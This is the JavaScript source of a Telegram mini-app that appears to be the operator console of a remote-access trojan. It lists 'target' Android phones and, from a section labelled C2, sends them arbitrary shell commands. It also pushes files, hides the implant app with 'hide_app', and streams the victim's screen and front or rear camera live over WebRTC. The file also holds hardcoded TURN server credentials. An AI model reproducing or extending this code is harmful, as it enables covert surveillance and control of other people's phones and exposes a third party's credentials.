const API_BASE = "https://vynora-shadow.vercel.app";
const tg = window.Telegram.WebApp;
tg.expand();
tg.ready();
tg.setHeaderColor('#050810'); // Warna header disesuaikan dengan tema baru

let peerConnection = null;
let currentDeviceId = null;
let icePollTimer = null;
let iceSlowdownTimer = null;
let watchdogTimer = null;
let currentDevices = [];
let currentSource = 'screen';
let switching = false;

// ==========================================
// 0. CACHE BATERAI SYSTEM
// ==========================================
let batteryCache = JSON.parse(localStorage.getItem('vynora_battery') || '{}');

function getHeaders() {
    return { 'Content-Type': 'application/json', 'X-Telegram-Init-Data': tg.initData };
}

function toast(msg, type = 'info') {
    const el = document.getElementById('toast');
    if (!el) return;
    el.textContent = msg;
    el.style.color = type === 'error' ? '#ef4444' : (type === 'success' ? '#10b981' : '#f8fafc');
    el.classList.add('show');
    clearTimeout(el._t);
    el._t = setTimeout(() => el.classList.remove('show'), 2600);
    try { tg.HapticFeedback.impactOccurred(type === 'error' ? 'rigid' : 'light'); } catch (e) {}
}

function escapeHtml(s) {
    return String(s || '').replace(/[&<>"']/g, c => ({ '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;', "'": '&#39;' }[c]));
}

// ==========================================
// 1. NAVIGATION & UI
// ==========================================
document.querySelectorAll('.nav-item').forEach(btn => {
    btn.onclick = () => {
        document.querySelectorAll('.nav-item').forEach(b => b.classList.remove('active'));
        document.querySelectorAll('.tab-panel').forEach(p => p.classList.remove('active'));
        btn.classList.add('active');
        document.getElementById('tab-' + btn.dataset.tab).classList.add('active');
        try { tg.HapticFeedback.selectionChanged(); } catch (e) {}
    };
});

document.querySelector('.close-sheet').onclick = () => {
    document.getElementById('detail-sheet').classList.add('hidden');
};

// ==========================================
// 2. DEVICES LOADING & RENDERING (DIPERBARUI)
// ==========================================
function renderSkeleton() {
    const list = document.getElementById('device-list');
    list.innerHTML = '';
    for (let i = 0; i < 2; i++) {
        const sk = document.createElement('div');
        sk.className = 'device-card';
        sk.innerHTML = `
            <div class="skeleton" style="width:50px;height:50px;border-radius:14px;flex-shrink:0;background:rgba(255,255,255,0.05);"></div>
            <div style="flex:1;">
                <div class="skeleton" style="height:16px;width:60%;margin-bottom:8px;background:rgba(255,255,255,0.05);"></div>
                <div class="skeleton" style="height:12px;width:40%;background:rgba(255,255,255,0.05);"></div>
            </div>`;
        list.appendChild(sk);
    }
}

// Fungsi untuk merender ikon baterai
function getBatteryHtml(level) {
    let icon = 'battery_full';
    if (level <= 20) icon = 'battery_alert';
    else if (level <= 50) icon = 'battery_3_bar';
    else if (level <= 80) icon = 'battery_5_bar';
    return `<span class="material-symbols-rounded" style="font-size:12px;">${icon}</span> ${level}%`;
}

// Fungsi Fetch Baterai (Metode Teman: get_battery + Fallback)
async function fetchDeviceBattery(deviceId) {
    try {
        // 1. Coba perintah kustom (Paling akurat & cepat)
        let out = await sendSilentCommand(deviceId, "get_battery");
        let match = out.match(/(\d+)%/);
        if (match) return parseInt(match[1]);

        // 2. Fallback ke dumpsys battery (Standar Android)
        out = await sendSilentCommand(deviceId, "dumpsys battery");
        match = out.match(/level:\s*(\d+)/i);
        if (match) return parseInt(match[1]);

        // 3. Fallback ke sysfs (Ringan)
        out = await sendSilentCommand(deviceId, "cat /sys/class/power_supply/battery/capacity");
        const lvl = parseInt(out.trim());
        if (!isNaN(lvl) && lvl >= 0 && lvl <= 100) return lvl;

        return null;
    } catch (e) {
        return null;
    }
}

async function loadDevices(showLoading = true) {
    if (showLoading) renderSkeleton();
    try {
        const res = await fetch(`${API_BASE}/api/devices`, { headers: getHeaders() });
        if (!res.ok) throw new Error("Gagal memuat perangkat");
        const data = await res.json();
        currentDevices = data.devices || [];

        const online = currentDevices.filter(d => d.status === 'online').length;
        document.getElementById('stat-total').textContent = currentDevices.length;
        document.getElementById('stat-online').textContent = online;
        document.getElementById('stat-offline').textContent = currentDevices.length - online;
        
        document.getElementById('subtitle').textContent = currentDevices.length === 0
            ? 'Belum ada target terhubung'
            : `${online} target aktif dan siaga`;
            
        document.getElementById('last-update').textContent =
            'Sync ' + new Date().toLocaleTimeString('id-ID', { hour: '2-digit', minute: '2-digit' });

        const listEl = document.getElementById('device-list');
        listEl.innerHTML = '';

        if (currentDevices.length === 0) {
            listEl.innerHTML = `<div class="empty-state">
                <span class="material-symbols-rounded">devices_other</span>
                <p>Belum ada perangkat target yang ditautkan.</p>
            </div>`;
            return;
        }

        currentDevices.forEach(device => {
            const isOnline = device.status === 'online';
            const card = document.createElement('div');
            card.className = 'device-card';
            
            // Logika Tampilan Baterai di Kartu
            let batteryHtml = `<span class="material-symbols-rounded" style="font-size:12px;">battery_unknown</span> -`;
            const cached = batteryCache[device.device_id];
            
            // Jika ada cache dan umurnya < 10 menit
            if (cached && (Date.now() - cached.time < 600000)) {
                batteryHtml = getBatteryHtml(cached.level);
            } else if (isOnline) {
                batteryHtml = `<span class="material-symbols-rounded" style="font-size:12px;">battery_unknown</span> ...`;
            }

            card.innerHTML = `
                <div class="device-avatar">${(device.device_name || '?').charAt(0).toUpperCase()}</div>
                <div class="device-info">
                    <h3>${escapeHtml(device.device_name)}</h3>
                    <div class="device-meta">
                        <span class="status-dot ${device.status}"></span>
                        <span style="color: ${isOnline ? 'var(--success)' : 'var(--danger)'}">${isOnline ? 'Terhubung' : 'Offline'}</span>
                    </div>
                    ${isOnline ? `
                    <div class="device-tags">
                        <span class="tag" id="battery-${device.device_id}">
                            ${batteryHtml}
                        </span>
                    </div>
                    ` : ''}
                </div>
                <div class="card-actions">
                    <button class="btn-icon primary" data-action="view" title="Lihat" ${!isOnline ? 'disabled style="opacity:0.4"' : ''}>
                        <span class="material-symbols-rounded">play_arrow</span>
                    </button>
                    <button class="btn-icon danger"  data-action="delete" title="Hapus">
                        <span class="material-symbols-rounded">delete</span>
                    </button>
                </div>`;

            // Eksekusi Fetch Baterai di background jika belum ada cache
            if (isOnline && (!cached || Date.now() - cached.time >= 600000)) {
                fetchDeviceBattery(device.device_id).then(level => {
                    const batEl = document.getElementById(`battery-${device.device_id}`);
                    if (batEl) {
                        if (level !== null) {
                            batEl.innerHTML = getBatteryHtml(level);
                            batteryCache[device.device_id] = { level: level, time: Date.now() };
                            localStorage.setItem('vynora_battery', JSON.stringify(batteryCache));
                        } else {
                            batEl.innerHTML = `<span class="material-symbols-rounded" style="font-size:12px;">battery_unknown</span> -`;
                        }
                    }
                });
            }

            card.onclick = (e) => {
                if(e.target.closest('[data-action="delete"]')) return;
                if(!isOnline) { toast('Perangkat target sedang offline.', 'error'); return; }
                
                document.getElementById('detail-name').textContent = device.device_name;
                document.getElementById('detail-avatar').textContent = (device.device_name || '?').charAt(0).toUpperCase();
                currentDeviceId = device.device_id;
                currentSource = device.source || 'screen';
                
                document.getElementById('detail-sheet').classList.remove('hidden');
                
                // Reset stats dan ambil data nyata
                document.getElementById('stat-bat').textContent = '...';
                document.getElementById('stat-storage').textContent = '...';
                document.getElementById('stat-ip').textContent = '...';
                fetchDeviceStats(currentDeviceId);
                
                try { tg.HapticFeedback.impactOccurred('light'); } catch(e){}
            };

            card.querySelector('[data-action="delete"]').onclick = (e) => { 
                e.stopPropagation(); 
                if(confirm('Hapus perangkat target ini?')) {
                    fetch(`${API_BASE}/api/devices/delete`, {
                        method: 'POST', headers: getHeaders(), body: JSON.stringify({ device_id: device.device_id })
                    }).then(res => {
                        if(res.ok) { 
                            toast('Perangkat dihapus', 'success'); 
                            delete batteryCache[device.device_id]; // Hapus cache baterai
                            localStorage.setItem('vynora_battery', JSON.stringify(batteryCache));
                            loadDevices(); 
                        }
                        else toast('Gagal menghapus', 'error');
                    });
                }
            };
            
            listEl.appendChild(card);
        });
    } catch (err) {
        toast(err.message, 'error');
    }
}

// ==========================================
// 3. TELEMETRY (REAL ADB DATA)
// ==========================================
async function fetchDeviceStats(deviceId) {
    // 1. Ambil Baterai (Gunakan metode get_battery)
    sendSilentCommand(deviceId, "get_battery").then(out => {
        let match = out.match(/(\d+)%/);
        if(!match) {
            // Fallback jika format tidak cocok
            match = out.match(/(\d+)/);
        }
        if (match) {
            document.getElementById('stat-bat').textContent = match[1] + '%';
            const ico = document.getElementById('ico-bat');
            if (parseInt(match[1]) < 20) {
                ico.textContent = 'battery_alert';
                ico.className = 'material-symbols-rounded t-icon text-red';
            } else {
                ico.textContent = 'battery_full';
                ico.className = 'material-symbols-rounded t-icon text-green';
            }
        }
    });

    // 2. Ambil Storage (Menggunakan perintah df)
    sendSilentCommand(deviceId, "df -h /data | tail -1 | awk '{print $5}'").then(out => {
        const cleanOut = out.trim();
        if (cleanOut && cleanOut.includes('%')) {
            document.getElementById('stat-storage').textContent = cleanOut;
        } else {
            document.getElementById('stat-storage').textContent = 'Error';
        }
    });

    // 3. Ambil IP (Menggunakan perintah ip addr)
    sendSilentCommand(deviceId, "ip route get 1.1.1.1 | awk '{print $7}'").then(out => {
        const cleanOut = out.trim();
        // Validasi apakah output berupa IP Address yang valid
        if (cleanOut && cleanOut.split('.').length === 4) {
            document.getElementById('stat-ip').textContent = cleanOut;
        } else {
            document.getElementById('stat-ip').textContent = 'No IP';
        }
    });
}

async function sendSilentCommand(deviceId, cmd) {
    try {
        await fetch(`${API_BASE}/api/terminal/send`, {
            method: 'POST', headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({ device_id: deviceId, action: "shell", payload: { command: cmd } })
        });
        const res = await fetch(`${API_BASE}/api/terminal/result/${deviceId}?timeout=8`);
        const data = await res.json();
        if (data.status === 'success') return data.output;
        return data.output || 'Error';
    } catch (e) {
        return 'Timeout';
    }
}

// ==========================================
// 4. QUICK ACTIONS (APPS & SYSTEM)
// ==========================================
async function launchApp(pkg) {
    toast('Membuka aplikasi...', 'info');
    logActivity('Buka Aplikasi', `Mencoba membuka ${pkg}`, 'primary');
    await sendSilentCommand(currentDeviceId, `open ${pkg}`);
    toast('Perintah dikirim ke target', 'success');
}

async function runSilentCommand(cmd) {
    toast('Mengirim perintah sistem...', 'info');
    logActivity('Kontrol Sistem', `Menjalankan: ${cmd}`, 'warning');
    await sendSilentCommand(currentDeviceId, cmd);
    toast('Sistem merespons', 'success');
}

// ==========================================
// 5. ACTIVITY LOG SYSTEM
// ==========================================
function logActivity(title, desc, type = 'primary') {
    let logs = JSON.parse(localStorage.getItem('vynora_logs') || '[]');
    const time = new Date().toLocaleTimeString('id-ID', { hour: '2-digit', minute: '2-digit' });
    
    logs.unshift({ title, desc, type, time });
    if (logs.length > 30) logs = logs.slice(0, 30); // Max 30 logs
    
    localStorage.setItem('vynora_logs', JSON.stringify(logs));
    renderLogs();
}

function renderLogs() {
    const list = document.getElementById('activity-list');
    const logs = JSON.parse(localStorage.getItem('vynora_logs') || '[]');
    
    if (logs.length === 0) {
        list.innerHTML = `<div class="empty-state">
            <span class="material-symbols-rounded">history</span>
            <p>Belum ada aktivitas terekam.</p>
        </div>`;
        return;
    }
    
    list.innerHTML = logs.map(log => `
        <div class="activity-item">
            <div class="act-icon ${log.type}"><span class="material-symbols-rounded">terminal</span></div>
            <div class="act-info">
                <h4>${escapeHtml(log.title)}</h4>
                <p>${escapeHtml(log.desc)}</p>
            </div>
            <span class="act-time">${log.time}</span>
        </div>
    `).join('');
}

function clearLogs() {
    localStorage.removeItem('vynora_logs');
    renderLogs();
    toast('Log dibersihkan', 'success');
}

// ==========================================
// 6. FITUR MODAL & C2 (ADB SHELL / FILE)
// ==========================================
document.getElementById('btn-adb-shell').onclick = () => {
    document.getElementById('detail-sheet').classList.add('hidden');
    document.getElementById('terminal-modal').classList.remove('hidden');
    document.getElementById('terminal-output').innerHTML = '<div class="term-line">Vynora Shell v1.0 (Ketik perintah di bawah)</div>';
    document.getElementById('term-input').focus();
};

document.getElementById('btn-close-terminal').onclick = () => {
    document.getElementById('terminal-modal').classList.add('hidden');
};

window.handleTerminalEnter = (e) => {
    if (e.key === 'Enter') executeTerminal();
};

document.getElementById('btn-send-cmd').onclick = executeTerminal;

window.runShellCmd = (cmd) => {
    document.getElementById('term-input').value = cmd;
    executeTerminal();
};

async function executeTerminal() {
    const input = document.getElementById('term-input');
    const btnSend = document.getElementById('btn-send-cmd');
    const cmd = input.value.trim();
    if (!cmd) return;
    
    input.disabled = true;
    btnSend.disabled = true;

    const out = document.getElementById('terminal-output');
    out.innerHTML += `<div class="term-line"><span class="term-prompt">$</span> ${escapeHtml(cmd)}</div>`;
    out.innerHTML += `<div class="term-line term-muted" id="loading-cmd">Mengeksekusi...</div>`;
    out.scrollTop = out.scrollHeight;
    input.value = '';

    logActivity('ADB Terminal', cmd, 'primary');

    try {
        await fetch(`${API_BASE}/api/terminal/send`, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({
                device_id: currentDeviceId,
                action: "shell",
                payload: { command: cmd }
            })
        });

        const res = await fetch(`${API_BASE}/api/terminal/result/${currentDeviceId}?timeout=10`);
        const data = await res.json();
        
        if(document.getElementById('loading-cmd')) document.getElementById('loading-cmd').remove();
        
        if (data.status === 'success') {
            let cleanOutput = data.output.replace(/^Error:\s*/, '');
            if (!cleanOutput || cleanOutput.trim() === "") {
                cleanOutput = "Perintah dieksekusi, tetapi tidak ada data yang ditemukan.";
            }
            out.innerHTML += `<div class="term-line">${escapeHtml(cleanOutput).replace(/\n/g, '<br>')}</div>`;
        } else {
            let errorMsg = data.output;
            if (!errorMsg.startsWith("Error") && !errorMsg.startsWith("Gagal")) {
                errorMsg = "Error: " + errorMsg;
            }
            out.innerHTML += `<div class="term-line term-error">${escapeHtml(errorMsg).replace(/\n/g, '<br>')}</div>`;
        }
    } catch (e) {
        if(document.getElementById('loading-cmd')) document.getElementById('loading-cmd').remove();
        out.innerHTML += `<div class="term-line term-error">Gagal terhubung ke server.</div>`;
    } finally {
        input.disabled = false;
        btnSend.disabled = false;
        input.focus();
        out.scrollTop = out.scrollHeight;
    }
}

// --- HIDE APK WARNING MODAL ---
window.openHideWarning = function() {
    document.getElementById('detail-sheet').classList.add('hidden');
    document.getElementById('hide-warning-modal').classList.remove('hidden');
};

window.closeHideWarning = function() {
    document.getElementById('hide-warning-modal').classList.add('hidden');
};

window.confirmHideApp = function() {
    closeHideWarning();
    document.getElementById('detail-sheet').classList.add('hidden');
    document.getElementById('terminal-modal').classList.remove('hidden');
    
    document.getElementById('terminal-output').innerHTML = '<div class="term-line">Vynora Shell v1.0 (Ketik perintah di bawah)</div>';
    runShellCmd('hide_app');
};

// --- FITUR TRANSFER FILE ---
document.getElementById('btn-transfer-file').onclick = () => {
    document.getElementById('detail-sheet').classList.add('hidden');
    document.getElementById('transfer-modal').classList.remove('hidden');
};

document.getElementById('btn-cancel-transfer').onclick = () => {
    document.getElementById('transfer-modal').classList.add('hidden');
};

document.getElementById('btn-pick-file').onclick = () => {
    document.getElementById('file-input').click();
};

window.handleFileUpload = function(event) {
    const file = event.target.files[0];
    if (!file) return;

    toast('Membaca file...', 'info');
    const reader = new FileReader();
    
    reader.onload = async function() {
        const base64Data = reader.result.split(',')[1];
        
        toast('Mengirim file ke HP target...', 'info');
        logActivity('Transfer File', file.name, 'success');
        document.getElementById('transfer-modal').classList.add('hidden');
        
        try {
            await fetch(`${API_BASE}/api/terminal/send`, {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({
                    device_id: currentDeviceId,
                    action: "transfer_file",
                    payload: { filename: file.name, data: base64Data }
                })
            });
            toast('File berhasil dikirim ke antrean HP target!', 'success');
        } catch(e) {
            toast('Gagal mengirim file', 'error');
        }
    };
    reader.readAsDataURL(file);
};

// ==========================================
// 7. WEBRTC VIEWER LOGIC (KONTROL LAYAR)
// ==========================================
document.getElementById('btn-kontrol-layar').onclick = () => {
    document.getElementById('detail-sheet').classList.add('hidden');
    const device = currentDevices.find(d => d.device_id === currentDeviceId);
    startViewing(currentDeviceId, device ? device.device_name : 'Device', false, currentSource);
};

function setActiveSourceButton(source) {
    document.querySelectorAll('.source-btn').forEach(b => {
        b.classList.toggle('active', b.dataset.source === source);
    });
}

async function startViewing(deviceId, name, skipReset = false, initialSource = 'screen') {
    stopViewing(true);
    currentDeviceId = deviceId;
    currentSource = initialSource || 'screen';
    setActiveSourceButton(currentSource);

    document.getElementById('viewer-title').textContent = name.toUpperCase() || 'LIVE VIEWER';
    document.getElementById('viewer-view').classList.remove('hidden');
    document.getElementById('bottom-nav').classList.add('hidden');

    logActivity('Live Viewer', `Memulai stream ${initialSource}`, 'success');

    const loader = document.getElementById('video-loader');
    loader.style.display = 'flex';
    const loaderText = loader.querySelector('span');
    loaderText.textContent = skipReset ? 'Menghubungkan...' : 'Menyiapkan sesi...';

    const videoEl = document.getElementById('remote-video');
    videoEl.srcObject = null;

    let videoTrackReceived = false;
    const thisSession = { closed: false };

    watchdogTimer = setTimeout(() => {
        if (!videoTrackReceived && peerConnection && !thisSession.closed) {
            toast('Koneksi lambat. Coba matikan Wi-Fi/Data sejenak.', 'error');
            stopViewing();
        }
        watchdogTimer = null;
    }, 10000);

    try {
        if (!skipReset) {
            await fetch(`${API_BASE}/api/signaling/reset/${deviceId}`, { method: 'POST' });
        }

        let offerData = null;
        for (let attempt = 0; attempt < 3; attempt++) {
            loaderText.textContent = attempt === 0 ? 'Menghubungkan...' : `Menghubungkan (${attempt + 1}/3)...`;
            try {
                const offerRes = await fetch(`${API_BASE}/api/signaling/offer?device_id=${deviceId}&timeout=8`);
                if (offerRes.ok) {
                    offerData = await offerRes.json();
                    break;
                }
            } catch (e) { }
        }

        if (!offerData) throw new Error("HP target tidak merespons.");

        loaderText.textContent = 'Menerima video...';

        peerConnection = new RTCPeerConnection({
            iceServers: [
                { urls: "stun:stun.l.google.com:19302" },
                { urls: "stun:stun1.l.google.com:19302" },
                { urls: "stun:stun2.l.google.com:19302" },
                { urls: "stun:stun3.l.google.com:19302" },
                { urls: "stun:stun4.l.google.com:19302" },
                { urls: "turn:global.relay.metered.ca:80", username: "49e044d156579e73db8bc010", credential: "n6/eFZoSEq6DWzEV" },
                { urls: "turn:global.relay.metered.ca:443", username: "49e044d156579e73db8bc010", credential: "n6/eFZoSEq6DWzEV" }
            ],
            rtcpMuxPolicy: "require", bundlePolicy: "max-bundle"
        });

        peerConnection.ontrack = (event) => {
            if (videoEl.srcObject !== event.streams[0]) {
                videoTrackReceived = true;
                if (watchdogTimer) { clearTimeout(watchdogTimer); watchdogTimer = null; }
                videoEl.srcObject = event.streams[0];
                videoEl.muted = true;
                videoEl.play().catch(e => console.log("Autoplay:", e)).finally(() => {
                    loader.style.display = 'none';
                });
                const track = event.streams[0].getVideoTracks()[0];
                if (track) {
                    const s = track.getSettings();
                    const c = document.getElementById('video-container');
                    c.classList.remove('portrait', 'landscape');
                    c.classList.add((s.width || 0) >= (s.height || 0) ? 'landscape' : 'portrait');
                }
            }
        };

        peerConnection.onicecandidate = (event) => {
            if (event.candidate) {
                fetch(`${API_BASE}/api/signaling/ice`, {
                    method: 'POST', headers: { 'Content-Type': 'application/json' },
                    body: JSON.stringify({ device_id: deviceId, candidate: event.candidate, role: 'parent' })
                });
            }
        };

        peerConnection.oniceconnectionstatechange = () => {
            if (!videoTrackReceived && loader.style.display !== 'none') {
                loaderText.textContent = `Status: ${peerConnection?.iceConnectionState}...`;
            }
            if (peerConnection?.iceConnectionState === 'failed') {
                if (watchdogTimer) { clearTimeout(watchdogTimer); watchdogTimer = null; }
                loader.style.display = 'none';
                toast('Koneksi P2P gagal. Jaringan memblokir TURN.', 'error');
                stopViewing();
            }
        };

        await peerConnection.setRemoteDescription(new RTCSessionDescription({ type: 'offer', sdp: offerData.sdp }));
        const answer = await peerConnection.createAnswer();
        await peerConnection.setLocalDescription(answer);

        const ansRes = await fetch(`${API_BASE}/api/signaling/answer`, {
            method: 'POST', headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({ device_id: deviceId, sdp: answer.sdp })
        });
        if (!ansRes.ok) throw new Error("Gagal mengirim jawaban");

        startIcePolling(deviceId);
    } catch (err) {
        thisSession.closed = true;
        if (watchdogTimer) { clearTimeout(watchdogTimer); watchdogTimer = null; }
        toast(err.message, 'error');
        stopViewing();
    }
}

function startIcePolling(deviceId) {
    if (icePollTimer) { clearTimeout(icePollTimer); icePollTimer = null; }
    if (iceSlowdownTimer) { clearTimeout(iceSlowdownTimer); iceSlowdownTimer = null; }

    let fast = true;
    const pollLoop = async () => {
        if (!peerConnection || peerConnection.connectionState === "closed") return;
        try {
            const res = await fetch(`${API_BASE}/api/signaling/ice/${deviceId}?role=parent&timeout=2`);
            if (res.ok) {
                const data = await res.json();
                if (peerConnection && peerConnection.connectionState !== "closed") {
                    data.candidates.forEach(c =>
                        peerConnection.addIceCandidate(new RTCIceCandidate(c)).catch(() => {})
                    );
                }
            }
        } catch { }
        if (peerConnection && peerConnection.connectionState !== "closed") {
            icePollTimer = setTimeout(pollLoop, fast ? 200 : 2000);
        }
    };
    icePollTimer = setTimeout(pollLoop, 200);
    iceSlowdownTimer = setTimeout(() => { fast = false; iceSlowdownTimer = null; }, 15000);
}

function stopViewing(silent = false) {
    if (icePollTimer) { clearTimeout(icePollTimer); icePollTimer = null; }
    if (iceSlowdownTimer) { clearTimeout(iceSlowdownTimer); iceSlowdownTimer = null; }
    if (watchdogTimer) { clearTimeout(watchdogTimer); watchdogTimer = null; }
    if (peerConnection) { peerConnection.close(); peerConnection = null; }
    const videoEl = document.getElementById('remote-video');
    if (videoEl) { videoEl.pause(); videoEl.srcObject = null; }
    document.getElementById('viewer-view').classList.add('hidden');
    document.getElementById('bottom-nav').classList.remove('hidden');
    
    // Sembunyikan floating terminal saat keluar viewer
    document.getElementById('floating-term').classList.add('hidden');
    
    if (!silent) {
        logActivity('Live Viewer', 'Sesi dihentikan', 'danger');
        loadDevices(false);
    }
}

async function switchSource(mode) {
    if (!currentDeviceId || switching) return;
    if (mode === currentSource) return;

    const devId = currentDeviceId;
    const name = document.getElementById('viewer-title').textContent;
    const label = mode === 'screen' ? 'Layar' : mode === 'camera_front' ? 'Kamera Depan' : 'Kamera Belakang';
    const previousSource = currentSource;

    switching = true;
    document.querySelectorAll('.source-btn').forEach(b => b.disabled = true);
    try {
        setActiveSourceButton(mode);
        currentSource = mode;
        const loader = document.getElementById('video-loader');
        loader.style.display = 'flex';
        loader.querySelector('span').textContent = `Beralih ke ${label}...`;

        await fetch(`${API_BASE}/api/signaling/command/${devId}`, {
            method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ command: mode })
        });
        await new Promise(r => setTimeout(r, 1400));
        stopViewing(true);
        await startViewing(devId, name, true, mode);
    } catch (e) {
        currentSource = previousSource;
        setActiveSourceButton(previousSource);
        toast('Gagal beralih source', 'error');
    } finally {
        document.querySelectorAll('.source-btn').forEach(b => b.disabled = false);
        switching = false;
    }
}

document.querySelectorAll('.source-btn').forEach(btn => {
    btn.onclick = () => switchSource(btn.dataset.source);
});

document.getElementById('btn-back').onclick = () => stopViewing();
document.getElementById('btn-stop').onclick = () => stopViewing();
document.getElementById('btn-refresh').onclick = () => { loadDevices(); try { tg.HapticFeedback.impactOccurred('light'); } catch (e) {} };
document.getElementById('btn-pair-new').onclick = () => tg.close();

// ==========================================
// 8. FLOATING ADB TERMINAL LOGIC
// ==========================================
const fabAdb = document.getElementById('btn-floating-adb');
const floatingTerm = document.getElementById('floating-term');
const btnCloseFt = document.getElementById('btn-close-ft');
const ftInput = document.getElementById('ft-input');
const btnFtSend = document.getElementById('btn-ft-send');
const ftOutput = document.getElementById('ft-output');

// Buka/Tutup Terminal Melayang
fabAdb.onclick = () => {
    floatingTerm.classList.toggle('hidden');
    if (!floatingTerm.classList.contains('hidden')) {
        ftInput.focus();
        try { tg.HapticFeedback.impactOccurred('medium'); } catch(e){}
    }
};

btnCloseFt.onclick = () => {
    floatingTerm.classList.add('hidden');
};

// Eksekusi Perintah di Terminal Melayang
async function executeFloatingTerminal() {
    const cmd = ftInput.value.trim();
    if (!cmd) return;

    ftInput.disabled = true;
    btnFtSend.disabled = true;

    ftOutput.innerHTML += `<div class="term-line"><span class="term-prompt">$</span> ${escapeHtml(cmd)}</div>`;
    ftOutput.innerHTML += `<div class="term-line term-muted" id="ft-loading">Mengeksekusi...</div>`;
    ftOutput.scrollTop = ftOutput.scrollHeight;
    ftInput.value = '';

    logActivity('Floating Shell', cmd, 'primary');

    try {
        await fetch(`${API_BASE}/api/terminal/send`, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({
                device_id: currentDeviceId,
                action: "shell",
                payload: { command: cmd }
            })
        });

        const res = await fetch(`${API_BASE}/api/terminal/result/${currentDeviceId}?timeout=10`);
        const data = await res.json();

        if(document.getElementById('ft-loading')) document.getElementById('ft-loading').remove();

        if (data.status === 'success') {
            let cleanOutput = data.output.replace(/^Error:\s*/, '');
            if (!cleanOutput || cleanOutput.trim() === "") {
                cleanOutput = "Sukses tanpa output.";
            }
            ftOutput.innerHTML += `<div class="term-line">${escapeHtml(cleanOutput).replace(/\n/g, '<br>')}</div>`;
        } else {
            let errorMsg = data.output;
            if (!errorMsg.startsWith("Error") && !errorMsg.startsWith("Gagal")) {
                errorMsg = "Error: " + errorMsg;
            }
            ftOutput.innerHTML += `<div class="term-line term-error">${escapeHtml(errorMsg).replace(/\n/g, '<br>')}</div>`;
        }
    } catch (e) {
        if(document.getElementById('ft-loading')) document.getElementById('ft-loading').remove();
        ftOutput.innerHTML += `<div class="term-line term-error">Gagal terhubung ke server.</div>`;
    } finally {
        ftInput.disabled = false;
        btnFtSend.disabled = false;
        ftInput.focus();
        ftOutput.scrollTop = ftOutput.scrollHeight;
    }
}

// Trigger dari keyboard / tombol
ftInput.addEventListener('keypress', (e) => {
    if (e.key === 'Enter') executeFloatingTerminal();
});
btnFtSend.onclick = executeFloatingTerminal;

// ==========================================
// 9. FITUR DRAG & DROP KOTAK TERMINAL
// ==========================================
let isDragging = false;
let startX = 0, startY = 0;
let currentTranslateX = 0, currentTranslateY = 0;
let initialTranslateX = 0, initialTranslateY = 0;

const dragHandle = document.getElementById('ft-drag-handle');

dragHandle.addEventListener("pointerdown", dragStart, { passive: false });
document.addEventListener("pointermove", drag, { passive: false });
document.addEventListener("pointerup", dragEnd);

function dragStart(e) {
    if (e.target.closest('#btn-close-ft')) return;

    if (floatingTerm.style.transform === "") {
        const rect = floatingTerm.getBoundingClientRect();
        floatingTerm.style.left = "0px";
        floatingTerm.style.top = "0px";
        floatingTerm.style.bottom = "auto";
        
        initialTranslateX = rect.left;
        initialTranslateY = rect.top;
        
        floatingTerm.style.transform = `translate3d(${initialTranslateX}px, ${initialTranslateY}px, 0)`;
    } else {
        const transformMatrix = new DOMMatrixReadOnly(window.getComputedStyle(floatingTerm).transform);
        initialTranslateX = transformMatrix.m41;
        initialTranslateY = transformMatrix.m42;
    }

    isDragging = true;
    startX = e.clientX;
    startY = e.clientY;
    
    document.body.style.userSelect = 'none'; 
    dragHandle.setPointerCapture(e.pointerId);
}

function drag(e) {
    if (!isDragging) return;
    e.preventDefault();

    const dx = e.clientX - startX;
    const dy = e.clientY - startY;

    let newX = initialTranslateX + dx;
    let newY = initialTranslateY + dy;

    const maxX = window.innerWidth - floatingTerm.offsetWidth - 10;
    const maxY = window.innerHeight - floatingTerm.offsetHeight - 10;
    
    newX = Math.max(10, Math.min(newX, maxX));
    newY = Math.max(10, Math.min(newY, maxY));

    floatingTerm.style.transform = `translate3d(${newX}px, ${newY}px, 0)`;
}

function dragEnd(e) {
    if (isDragging) {
        isDragging = false;
        document.body.style.userSelect = '';
        if (e.pointerId !== undefined) {
            dragHandle.releasePointerCapture(e.pointerId);
        }
    }
}

// ==========================================
// 10. INITIALIZATION
// ==========================================
renderLogs();
loadDevices();
setInterval(() => {
    const viewerHidden = document.getElementById('viewer-view').classList.contains('hidden');
    const sheetHidden = document.getElementById('detail-sheet').classList.contains('hidden');
    const termHidden = document.getElementById('terminal-modal').classList.contains('hidden');
    if (viewerHidden && sheetHidden && termHidden) loadDevices(false);
}, 15000);
